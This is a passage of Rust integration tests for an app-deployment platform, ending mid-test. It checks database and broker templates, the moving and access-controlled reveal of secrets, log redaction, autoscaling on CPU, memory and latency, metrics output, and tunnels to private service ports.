/// it read (its own variables as its deploy reads them, resolved as it). A caller roll secrets
/// refused isn't asked again by each deploy, until a move is asked for.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_to_a_template_database_reads_its_credentials_after_they_move() {
    use apps_control::integrations::{FolderVar, FolderWrite, SecretVar};
    struct Folders;
    // Each service's folder: (service, name, value, sensitive).
    static KEYS: Mutex<Vec<(String, String, String, bool)>> = Mutex::new(Vec::new());
    static REFUSE: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(true);
    static WRITES: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    #[async_trait]
    impl apps_control::integrations::SecretSource for Folders {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, service: &str) -> anyhow::Result<Vec<SecretVar>> {
            Ok(KEYS.lock().iter().filter(|k| k.0 == service).map(|(_, name, value, sensitive)| SecretVar { name: name.clone(), value: value.clone(), link: None, sensitive: *sensitive, plain: false, binding: None, folder: true }).collect())
        }
        async fn folder_available(&self, _: &str, _: &str, _: &str) -> bool {
            true
        }
        async fn write_folder(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, service: &str, set: Vec<FolderVar>, _: Vec<String>, _: bool, _: &str) -> anyhow::Result<FolderWrite> {
            WRITES.fetch_add(1, Ordering::SeqCst);
            anyhow::ensure!(!REFUSE.load(Ordering::SeqCst), "no write on the folder");
            KEYS.lock().extend(set.into_iter().map(|v| (service.to_string(), v.name, v.value, v.sensitive)));
            Ok(FolderWrite::Applied { seq: 1 })
        }
    }
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Folders)).await;
    let (st, db) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "db", "template": "mysql" }))).await;
    assert_eq!(st, StatusCode::CREATED, "{db}");
    let id = db["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", db["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let base = format!("/v1/apps/services/{id}/environments/production");
    let redeploy = |base: String, sid: String| {
        let w = &w;
        async move {
            let (st, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
            assert_eq!(st, StatusCode::ACCEPTED, "{d}");
            assert_eq!(settled(w, &sid, "production", d["id"].as_str().unwrap()).await["status"], "active");
            d
        }
    };

    // Refused: said once, and the next deploy doesn't ask again.
    assert_eq!(redeploy(base.clone(), id.clone()).await["variables_move"]["state"], "apps");
    assert!(redeploy(base.clone(), id.clone()).await.get("variables_move").is_none());
    assert_eq!(WRITES.load(Ordering::SeqCst), 1, "asked once");
    // Asked for: asked again; moved, and a deploy from the folder drops roll apps' copies.
    REFUSE.store(false, Ordering::SeqCst);
    let (st, m) = call(&w.api, "POST", &format!("{base}/variables/move"), None).await;
    assert_eq!((st, &m["state"]), (StatusCode::OK, &json!("moved")), "{m}");
    redeploy(base.clone(), id.clone()).await;
    assert_eq!(call(&w.api, "GET", &format!("{base}/variables"), None).await.1["store"]["state"], "folder");
    let password = KEYS.lock().iter().find(|k| k.0 == id && k.1 == "MYSQL_PASSWORD").map(|k| k.2.clone()).expect("moved");

    // A service linked to it, and one referring to it set after the move, read the folder.
    let (app, _) = image_service(&w, "blog", json!({"port": 80})).await;
    let app_id = app["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{id}"), Some(json!({}))).await.0, StatusCode::OK);
    let app_base = format!("/v1/apps/services/{app_id}/environments/production");
    call(&w.api, "PATCH", &format!("{app_base}/variables"), Some(json!({"set": {"WHO": "${{ db.MYSQL_USER }}", "FAKE_ECHO": "DATABASE_URL,WHO"}}))).await;
    let d = redeploy(app_base, app_id).await;
    let (_, body) = visit_deployment(&w, &host(&app["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    assert_eq!(body["vars"]["DATABASE_URL"], format!("mysql://app:{password}@db.production.internal:3306/app"), "{body}");
    assert_eq!(body["vars"]["WHO"], "app", "{body}");
}

/// MongoDB from its template (README, "MongoDB"): a private TCP image service on a volume, its
/// root password generated and sealed, which can't be made public. A service that links it gets
/// `MONGODB_URL` (against `admin`) and its parts, read at each deploy from wherever the database's
/// own variables are: after they move into its roll secrets folder, a password changed there is
/// what the next deploy of the linked service reads.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_mongodb_template_makes_a_private_database_a_link_reaches() {
    use apps_control::integrations::{FolderVar, FolderWrite, SecretVar};
    struct Folders;
    // Each service's folder: (service, name, value, sensitive).
    static KEYS: Mutex<Vec<(String, String, String, bool)>> = Mutex::new(Vec::new());
    #[async_trait]
    impl apps_control::integrations::SecretSource for Folders {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, service: &str) -> anyhow::Result<Vec<SecretVar>> {
            Ok(KEYS.lock().iter().filter(|k| k.0 == service).map(|(_, name, value, sensitive)| SecretVar { name: name.clone(), value: value.clone(), link: None, sensitive: *sensitive, plain: false, binding: None, folder: true }).collect())
        }
        async fn folder_available(&self, _: &str, _: &str, _: &str) -> bool {
            true
        }
        async fn write_folder(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, service: &str, set: Vec<FolderVar>, _: Vec<String>, _: bool, _: &str) -> anyhow::Result<FolderWrite> {
            KEYS.lock().extend(set.into_iter().map(|v| (service.to_string(), v.name, v.value, v.sensitive)));
            Ok(FolderWrite::Applied { seq: 1 })
        }
    }
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Folders)).await;
    let (st, e) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "open", "template": "mongodb", "run": {"public": true} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{e}");
    let (st, db) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "db", "template": "mongodb" }))).await;
    assert_eq!(st, StatusCode::CREATED, "{db}");
    let id = db["id"].as_str().unwrap().to_string();
    assert_eq!((&db["template"], db["source"]["image"].as_str()), (&json!("mongodb"), Some(apps_build::templates::MONGODB_IMAGE)), "{db}");
    let run = &db["run"];
    assert_eq!((&run["port"], &run["tcp"], &run["public"], &run["volume"]["mount"]), (&json!(27017), &json!(true), &json!(false), &json!("/data/db")), "{run}");
    settled(&w, &id, "production", db["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let base = format!("/v1/apps/services/{id}/environments/production");
    let (_, listed) = call(&w.api, "GET", &format!("{base}/variables"), None).await;
    assert!(listed["vars"].as_array().unwrap().iter().any(|x| x["name"] == "MONGO_INITDB_ROOT_PASSWORD" && x["sealed"] == true), "{listed}");

    // A linked service gets the database's URL and its parts.
    let (app, _) = image_service(&w, "blog", json!({"port": 80})).await;
    let app_id = app["id"].as_str().unwrap().to_string();
    let (st, l) = call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{id}"), Some(json!({}))).await;
    assert_eq!((st, &l["vars"]), (StatusCode::OK, &json!(["MONGODB_URL", "MONGODB_HOST", "MONGODB_PORT", "MONGODB_USER", "MONGODB_PASSWORD", "MONGODB_DATABASE"])), "{l}");
    let app_base = format!("/v1/apps/services/{app_id}/environments/production");
    let (_, v) = call(&w.api, "GET", &format!("{app_base}/variables/values"), None).await;
    let password = v["MONGODB_PASSWORD"].as_str().unwrap_or_else(|| panic!("{v}")).to_string();
    assert_eq!(password.len(), 32, "generated");
    // The app user (readWrite on its database, made once its first deploy is live), never root.
    assert_eq!(v["MONGODB_URL"], format!("mongodb://app:{password}@db.production.internal:27017/app"), "{v}");
    // A service made before the app user links root until its next deploy makes one.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"unset": ["MONGO_APP_USERNAME", "MONGO_APP_PASSWORD"]}))).await;
    let (_, v) = call(&w.api, "GET", &format!("{app_base}/variables/values"), None).await;
    assert!(v["MONGODB_URL"].as_str().unwrap().starts_with("mongodb://root:"), "{v}");
    let before = w.fake.commands_env.lock().len();
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let mut made = None;
    for _ in 0..400 {
        made = w.fake.commands_env.lock().iter().skip(before).find(|(_, c, e)| c.contains("createUser") && e.contains(&("ROLL_USER".into(), "app".into()))).cloned();
        let (_, v) = call(&w.api, "GET", &format!("{app_base}/variables/values"), None).await;
        if made.is_some() && v["MONGODB_URL"].as_str().is_some_and(|u| u.starts_with("mongodb://app:")) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let (_, command, env) = made.expect("the app user made in the server");
    let made_pw = env.iter().find(|(k, _)| k == "ROLL_PASSWORD").unwrap().1.clone();
    assert!(!command.contains(&made_pw), "{command}");
    let (_, v) = call(&w.api, "GET", &format!("{app_base}/variables/values"), None).await;
    assert_eq!(v["MONGODB_URL"], format!("mongodb://app:{made_pw}@db.production.internal:27017/app"), "{v}");

    // Its variables in its folder, and changed there: the linked service's next deploy reads that
    // (the app user it made is roll apps' own, which wins over the folder's).
    let (st, m) = call(&w.api, "POST", &format!("{base}/variables/move"), None).await;
    assert_eq!(st, StatusCode::OK, "{m}");
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(call(&w.api, "GET", &format!("{base}/variables"), None).await.1["store"]["state"], "folder");
    for k in KEYS.lock().iter_mut().filter(|k| k.0 == id && k.1 == "MONGO_INITDB_DATABASE") {
        k.2 = "shop".into();
    }
    call(&w.api, "PATCH", &format!("{app_base}/variables"), Some(json!({"set": {"FAKE_ECHO": "MONGODB_URL"}}))).await;
    let (_, r) = call(&w.api, "POST", &format!("{app_base}/redeploy"), Some(json!({}))).await;
    settled(&w, &app_id, "production", r["id"].as_str().unwrap()).await;
    let (st, body) = visit_deployment(&w, &host(&app["environments"][0]["url"]), r["id"].as_str().unwrap()).await;
    assert_eq!((st, &body["vars"]["MONGODB_URL"]), (StatusCode::OK, &json!(format!("mongodb://app:{made_pw}@db.production.internal:27017/shop"))), "{body}");
}

/// RabbitMQ from its template (README, "RabbitMQ"), made and linked as MongoDB is: a private TCP
/// image service on a volume, its password generated and sealed, which can't be made public, at
/// creation or after. A service that links it gets `AMQP_URL` (the vhost `/` as `%2F`) and its
/// parts, read at each deploy from wherever the broker's own variables are, its folder too.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_rabbitmq_template_makes_a_private_broker_a_link_reaches() {
    use apps_control::integrations::{FolderVar, FolderWrite, SecretVar};
    struct Folders;
    // Each service's folder: (service, name, value, sensitive).
    static KEYS: Mutex<Vec<(String, String, String, bool)>> = Mutex::new(Vec::new());
    #[async_trait]
    impl apps_control::integrations::SecretSource for Folders {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, service: &str) -> anyhow::Result<Vec<SecretVar>> {
            Ok(KEYS.lock().iter().filter(|k| k.0 == service).map(|(_, name, value, sensitive)| SecretVar { name: name.clone(), value: value.clone(), link: None, sensitive: *sensitive, plain: false, binding: None, folder: true }).collect())
        }
        async fn folder_available(&self, _: &str, _: &str, _: &str) -> bool {
            true
        }
        async fn write_folder(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, service: &str, set: Vec<FolderVar>, _: Vec<String>, _: bool, _: &str) -> anyhow::Result<FolderWrite> {
            KEYS.lock().extend(set.into_iter().map(|v| (service.to_string(), v.name, v.value, v.sensitive)));
            Ok(FolderWrite::Applied { seq: 1 })
        }
    }
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Folders)).await;
    let (st, e) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "open", "template": "rabbitmq", "run": {"public": true} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{e}");
    let (st, mq) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "mq", "template": "rabbitmq" }))).await;
    assert_eq!(st, StatusCode::CREATED, "{mq}");
    let id = mq["id"].as_str().unwrap().to_string();
    assert_eq!((&mq["template"], mq["source"]["image"].as_str()), (&json!("rabbitmq"), Some(apps_build::templates::RABBITMQ_IMAGE)), "{mq}");
    let run = &mq["run"];
    assert_eq!((&run["port"], &run["tcp"], &run["public"], &run["volume"]["mount"]), (&json!(5672), &json!(true), &json!(false), &json!("/var/lib/rabbitmq")), "{run}");
    let (st, e) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"public": true}}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{e}");
    settled(&w, &id, "production", mq["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let base = format!("/v1/apps/services/{id}/environments/production");
    let (_, listed) = call(&w.api, "GET", &format!("{base}/variables"), None).await;
    assert!(listed["vars"].as_array().unwrap().iter().any(|x| x["name"] == "RABBITMQ_DEFAULT_PASS" && x["sealed"] == true), "{listed}");

    // A linked service gets the broker's URL and its parts.
    let (app, _) = image_service(&w, "worker", json!({"port": 80})).await;
    let app_id = app["id"].as_str().unwrap().to_string();
    let (st, l) = call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{id}"), Some(json!({}))).await;
    assert_eq!((st, &l["vars"]), (StatusCode::OK, &json!(["AMQP_URL", "RABBITMQ_HOST", "RABBITMQ_PORT", "RABBITMQ_USER", "RABBITMQ_PASSWORD", "RABBITMQ_VHOST"])), "{l}");
    let app_base = format!("/v1/apps/services/{app_id}/environments/production");
    let (_, v) = call(&w.api, "GET", &format!("{app_base}/variables/values"), None).await;
    let password = v["RABBITMQ_PASSWORD"].as_str().unwrap_or_else(|| panic!("{v}")).to_string();
    assert_eq!(password.len(), 32, "generated");
    assert_eq!(v["AMQP_URL"], format!("amqp://app:{password}@mq.production.internal:5672/%2F"), "{v}");

    // Moved into its folder, and changed there: the linked service's next deploy reads that.
    let (st, m) = call(&w.api, "POST", &format!("{base}/variables/move"), None).await;
    assert_eq!(st, StatusCode::OK, "{m}");
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(call(&w.api, "GET", &format!("{base}/variables"), None).await.1["store"]["state"], "folder");
    for k in KEYS.lock().iter_mut().filter(|k| k.0 == id && k.1 == "RABBITMQ_APP_PASSWORD") {
        k.2 = "moved-0123456789".into();
    }
    call(&w.api, "PATCH", &format!("{app_base}/variables"), Some(json!({"set": {"FAKE_ECHO": "AMQP_URL"}}))).await;
    let (_, r) = call(&w.api, "POST", &format!("{app_base}/redeploy"), Some(json!({}))).await;
    settled(&w, &app_id, "production", r["id"].as_str().unwrap()).await;
    let (st, body) = visit_deployment(&w, &host(&app["environments"][0]["url"]), r["id"].as_str().unwrap()).await;
    assert_eq!((st, &body["vars"]["AMQP_URL"]), (StatusCode::OK, &json!("amqp://app:moved-0123456789@mq.production.internal:5672/%2F")), "{body}");
}

/// Project secrets in an environment's values are shown only to whom roll secrets would show
/// them: otherwise the reveal is a 403 naming them, never a partial answer.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn secret_values_are_revealed_only_as_roll_secrets_allows() {
    struct FakeSecrets;
    // Which version of the secrets is current (its digest, and DB_PASSWORD's value).
    static VERSION: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);
    #[async_trait]
    impl apps_control::integrations::SecretSource for FakeSecrets {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn digest(&self, _: &str, _: &str) -> anyhow::Result<Option<String>> {
            Ok(Some(format!("v{}", VERSION.load(std::sync::atomic::Ordering::SeqCst))))
        }
        // roll secrets' long poll: the digest once it differs from `since`.
        async fn wait_digest(&self, p: &str, e: &str, since: &str, wait: Duration) -> anyhow::Result<Option<String>> {
            let until = std::time::Instant::now() + wait;
            loop {
                let now = self.digest(p, e).await?;
                if now.as_deref() != Some(since) || std::time::Instant::now() >= until {
                    return Ok(now);
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
            let pw = match VERSION.load(std::sync::atomic::Ordering::SeqCst) {
                1 => "s3cret".to_string(),
                n => format!("s3cret-{n}"),
            };
            Ok(vec![
                apps_control::integrations::SecretVar { folder: false, binding: None, name: "DB_PASSWORD".into(), value: pw, link: None, sensitive: false, plain: false },
                apps_control::integrations::SecretVar { folder: false, binding: None, name: "SIGNING_KEY".into(), value: "only-for-runtimes".into(), link: None, sensitive: true, plain: false },
            ])
        }
        async fn may_reveal(&self, who: apps_control::integrations::Asker<'_>, _: &str, _: &str, _: &str, _: apps_control::integrations::Reveal<'_>) -> bool {
            who.operator
        }
        async fn ensure(&self, _: &str, env: &str) -> anyhow::Result<()> {
            ENSURED.lock().push(env.to_string());
            Ok(())
        }
    }
    static ENSURED: Mutex<Vec<String>> = Mutex::new(Vec::new());
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(FakeSecrets)).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    // A project secret is hidden in the log whatever its name or tag (GitHub Actions' rule).
    let sid = svc["id"].as_str().unwrap();
    w.apps.logs.sink(format!("env:{sid}/production"), apps_control::logs::Stream::Stdout).line("connecting with s3cret");
    let log = call(&w.api, "GET", &format!("/v1/apps/services/{sid}/environments/production/logs"), None).await.1.to_string();
    assert!(log.contains("connecting with ***") && !log.contains("s3cret"), "{log}");
    // A new environment's secrets have somewhere to go; a preview's are roll previews' to make.
    let envs = format!("/v1/apps/services/{}/environments", svc["id"].as_str().unwrap());
    call(&w.api, "PUT", &format!("{envs}/qa"), Some(json!({}))).await;
    call(&w.api, "PUT", &format!("{envs}/pr-1"), Some(json!({"ephemeral": true}))).await;
    assert_eq!(*ENSURED.lock(), ["production", "qa"]);
    let values = format!("/v1/apps/services/{}/environments/production/variables/values", svc["id"].as_str().unwrap());
    let (st, e) = call(&w.api, "GET", &values, None).await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{e}");
    assert!(e["error"].as_str().unwrap().contains("DB_PASSWORD") && !e.to_string().contains("s3cret"), "{e}");
    let mut req = Request::builder().uri(&values).body(Body::empty()).unwrap();
    req.extensions_mut().insert(roll_auth::Operator);
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let v: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(v["DB_PASSWORD"], "s3cret");
    // A sensitive one: to runtimes only, never in an answer, the operator's either.
    assert!(v.get("SIGNING_KEY").is_none() && !v.to_string().contains("only-for-runtimes"), "{v}");
    let (_, listed) = call(&w.api, "GET", values.trim_end_matches("/values"), None).await;
    assert!(listed["vars"].as_array().unwrap().iter().any(|x| x["name"] == "SIGNING_KEY" && x["sealed"] == true && x["source"] == "secret"), "{listed}");
    // A shell reads them all and a job can print them: the same rule.
    let base = values.trim_end_matches("/variables/values").to_string();
    // A secret changes after the deploy: the environment says so at once, by roll secrets' digest.
    assert_eq!(call(&w.api, "GET", &format!("{base}/pending"), None).await.1["secrets"], false);
    let _ = call(&w.api, "GET", &base, None).await;
    VERSION.store(2, std::sync::atomic::Ordering::SeqCst);
    assert_eq!(call(&w.api, "GET", &format!("{base}/pending"), None).await.1["secrets"], true);
    assert_eq!(call(&w.api, "GET", &base, None).await.1["needs_deploy"], true, "not after the minute's cache");
    // Set to redeploy on a change: its own long poll on the owner does it, once, within moments.
    assert!(w.apps.watch_secrets().await.is_empty(), "off by default");
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"redeploy_on_secrets": true}))).await;
    assert_eq!((st, &env["redeploy_on_secrets"]), (StatusCode::OK, &json!(true)), "{env}");
    // The redeploy the watch made, once it's live.
    let mut made = Vec::new();
    for _ in 0..300 {
        let (_, list) = call(&w.api, "GET", &format!("{base}/deploys"), None).await;
        made = list.as_array().unwrap().iter().filter(|d| d["message"] == "the project's secrets changed").cloned().collect::<Vec<Value>>();
        if !made.is_empty() && made.iter().all(|d| !["queued", "building", "deploying"].contains(&d["status"].as_str().unwrap_or(""))) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(made.len(), 1, "{made:?}");
    assert_eq!((made[0]["status"].as_str(), made[0]["trigger"].as_str()), (Some("active"), Some("settings")), "{made:?}");
    assert_eq!(call(&w.api, "GET", &format!("{base}/pending"), None).await.1["secrets"], false);
    assert!(w.apps.watch_secrets().await.is_empty(), "nothing moved since: the minute's pass adds nothing");
    assert_eq!(call(&w.api, "POST", &format!("{base}/shell/sessions"), None).await.0, StatusCode::FORBIDDEN);
    let (_, job) = call(&w.api, "POST", &format!("{base}/jobs"), Some(json!({"command": "exit 0"}))).await;
    assert_eq!(call(&w.api, "GET", &format!("{base}/jobs/{}/logs", job["id"].as_str().unwrap()), None).await.0, StatusCode::FORBIDDEN);
}


/// `run.cpu_target`, `run.memory_target` and `run.latency_target_ms`: a web service whose
/// instances stay over the target for the window gets another (one at a time), and goes back
/// down once they'd be under it.
///
/// The reaper's ticks are this test's own, ten seconds apart on a clock it moves by hand, and
/// the CPU each instance used between two of them is what it says ([`Fake::add_cpu`]): nothing
/// here is measured against the wall clock. Each clock starts an hour ahead of it, so the
/// background reaper's ticks (stamped before these) measure nothing in between.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_web_service_scales_on_its_cpu() {
    const TICK: Duration = Duration::from_secs(10);
    let w = world().await;
    let (svc, d) = image_service(&w, "render", json!({"port": 80, "min_instances": 1, "max_instances": 3, "cpu_target": 50})).await;
    assert_eq!(d["status"], "active", "{d}");
    let id = svc["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"cpu_target": 5}}))).await.0, StatusCode::BAD_REQUEST);
    let (mem, _) = image_service(&w, "memory", json!({"port": 80, "min_instances": 1, "max_instances": 3, "memory_target": 70})).await;
    let mid = mem["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{mid}"), Some(json!({"run": {"memory_target": 101}}))).await.0, StatusCode::BAD_REQUEST);
    fn running(w: &World, id: &str) -> Vec<String> {
        w.fake.instances(id).into_iter().filter(|(_, _, st)| *st == FakeState::Running).map(|(n, _, _)| n).collect()
    }
    /// One tick, ten seconds after the last: each running instance used `share` of its CPU
    /// (`run.cpu`, half a core) meanwhile.
    async fn tick(w: &World, id: &str, at: &mut Instant, share: f64) {
        for n in running(w, id) {
            w.fake.add_cpu(&n, share * 0.5 * TICK.as_secs_f64());
        }
        *at += TICK;
        w.apps.live(id, "production").tick_at(*at).await;
    }
    /// Ticks until `n` run: within three windows and waits, or never.
    async fn until(w: &World, id: &str, at: &mut Instant, share: f64, n: usize) {
        for _ in 0..36 {
            tick(w, id, at, share).await;
            if running(w, id).len() == n {
                return;
            }
        }
        panic!("never {n} running: {:?}", w.fake.instances(id));
    }
    let ahead = || Instant::now() + Duration::from_secs(3600);
    // Its floor, and its first measure: idle.
    let mut at = ahead();
    tick(&w, &id, &mut at, 0.0).await;
    assert_eq!(running(&w, &id).len(), 1, "{:?}", w.fake.instances(&id));
    let busy = running(&w, &id)[0].clone();
    // Over the target for half the window is no reason yet.
    for _ in 0..3 {
        tick(&w, &id, &mut at, 0.9).await;
    }
    assert_eq!(running(&w, &id).len(), 1, "half a minute at 90% isn't the window's: {:?}", w.fake.instances(&id));
    until(&w, &id, &mut at, 0.9, 2).await;
    // Each instance's own CPU and memory, its last hour by minute (Railway's per replica).
    let (_, m) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/metrics?minutes=60"), None).await;
    let each = m["by_instance"].as_array().unwrap_or_else(|| panic!("{m}"));
    let of = |n: &str| each.iter().find(|x| x["instance"] == n).cloned().unwrap_or_else(|| panic!("{n} in {m}"));
    let hot = of(&busy);
    assert!(hot["cpu"].as_array().unwrap().last().unwrap().as_f64().unwrap() > 0.1, "{hot}");
    assert_eq!(hot["memory_bytes"].as_array().unwrap().last().unwrap().as_u64(), Some(64 << 20), "{hot}");
    assert_eq!(hot["minutes"].as_array().unwrap().len(), hot["cpu"].as_array().unwrap().len());
    until(&w, &id, &mut at, 0.05, 1).await;
    // As a scraper reads them (Prometheus' text format).
    let req = Request::builder().uri(format!("/v1/apps/services/{id}/environments/production/metrics?format=prometheus")).body(Body::empty()).unwrap();
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert!(resp.headers()["content-type"].to_str().unwrap().starts_with("text/plain; version=0.0.4"));
    let text = String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap();
    assert!(text.contains(&format!("# TYPE roll_apps_instances gauge\nroll_apps_instances{{service=\"render\",service_id=\"{id}\",environment=\"production\"}} ")), "{text}");
    // On memory too (Render's target memory): over 70% of its 512 MB, another; under, back.
    let mut at = ahead();
    tick(&w, &mid, &mut at, 0.0).await;
    assert_eq!(running(&w, &mid).len(), 1, "{:?}", w.fake.instances(&mid));
    w.fake.set_memory(&running(&w, &mid)[0], 480 << 20);
    until(&w, &mid, &mut at, 0.0, 2).await;
    for n in running(&w, &mid) {
        w.fake.set_memory(&n, 64 << 20);
    }
    until(&w, &mid, &mut at, 0.0, 1).await;
    // On its answers' p95 (`run.latency_target_ms`, Heroku's response-time autoscaling): over the
    // target for the window, another instance, said with from, to and why (Render's scaling events).
    let (st, slow) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "slow", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "min_instances": 1, "max_instances": 3, "latency_target_ms": 50}, "variables": {"FAKE_SLOW_MS": "150"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{slow}");
    let sid = slow["id"].as_str().unwrap().to_string();
    settled(&w, &sid, "production", slow["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{sid}"), Some(json!({"run": {"latency_target_ms": 10}}))).await.0, StatusCode::BAD_REQUEST);
    let h = host(&slow["environments"][0]["url"]);
    let mut at = ahead();
    let mut scaled = false;
    // A window's p95 needs 20 answers: each tick closes the window they came in.
    for _ in 0..60 {
        futures::future::join_all((0..24).map(|_| visit(&w, &h, "/"))).await;
        at += Duration::from_secs(60);
        w.apps.live(&sid, "production").tick_at(at).await;
        if running(&w, &sid).len() >= 2 {
            scaled = true;
            break;
        }
    }
    let (_, log) = call(&w.api, "GET", &format!("/v1/apps/services/{sid}/environments/production/logs?tail=50"), None).await;
    assert!(scaled && log.to_string().contains("scaled out: p95 at"), "a second instance for its p95: {log}");
    let mut out = Value::Null;
    for _ in 0..500 {
        out = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().unwrap().iter().find(|e| e["kind"] == "scale.out" && e["service"] == sid.as_str()).cloned().unwrap_or(Value::Null);
        if !out.is_null() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(out["data"]["to"].as_u64() > out["data"]["from"].as_u64() && out["data"]["reason"].as_str().unwrap_or("").starts_with("p95 at"), "{out}");
}

/// A tunnel carries one TCP connection to a web service's port, private or not, waking it and
/// holding it awake; it's in the activity.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_tunnel_reaches_a_private_services_port() {
    use futures::{SinkExt, StreamExt};
    use tokio_tungstenite::tungstenite::Message;
    let w = world().await;
    let (svc, _) = image_service(&w, "internal", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    // Private, it answers no public name (the same 404 as an unknown address) and has no URL, at
    // once; public again, it answers again.
    let base = format!("/v1/apps/services/{id}/environments/production");
    let h = host(&call(&w.api, "GET", &base, None).await.1["url"]);
    assert_eq!(visit(&w, &h, "/").await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"public": false}}))).await.0, StatusCode::OK);
    assert_eq!(visit(&w, &h, "/").await.0, StatusCode::NOT_FOUND, "no deploy needed");
    assert!(call(&w.api, "GET", &base, None).await.1["url"].is_null());
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, w.api.clone()).into_future());
    let (mut ws, _) = tokio_tungstenite::connect_async(format!("ws://{at}/v1/apps/services/{id}/environments/production/tunnel")).await.unwrap();
    ws.send(Message::Binary(b"GET /through HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n".to_vec().into())).await.unwrap();
    let mut got = Vec::new();
    while let Some(Ok(m)) = ws.next().await {
        match m {
            // The app's end (`Connection: close`): an empty message.
            Message::Binary(b) if b.is_empty() => break,
            Message::Binary(b) => got.extend_from_slice(&b),
            Message::Close(_) => break,
            _ => {}
        }
    }
    let text = String::from_utf8_lossy(&got);
    assert!(text.starts_with("HTTP/1.1 200") && text.contains(r#""path":"/through""#), "{text}");
    let (_, act) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(act.to_string().contains("audit.tunnel.opened"), "{act}");
    // Another port of the app (a debugger's): reached inside its instance, whatever it publishes.
    let (mut ws, _) = tokio_tungstenite::connect_async(format!("ws://{at}/v1/apps/services/{id}/environments/production/tunnel?port=9229")).await.unwrap();
    ws.send(Message::Binary(b"debugger hello".to_vec().into())).await.unwrap();
    let mut got = Vec::new();
    while got.len() < 14 {
        match tokio::time::timeout(Duration::from_secs(5), ws.next()).await {
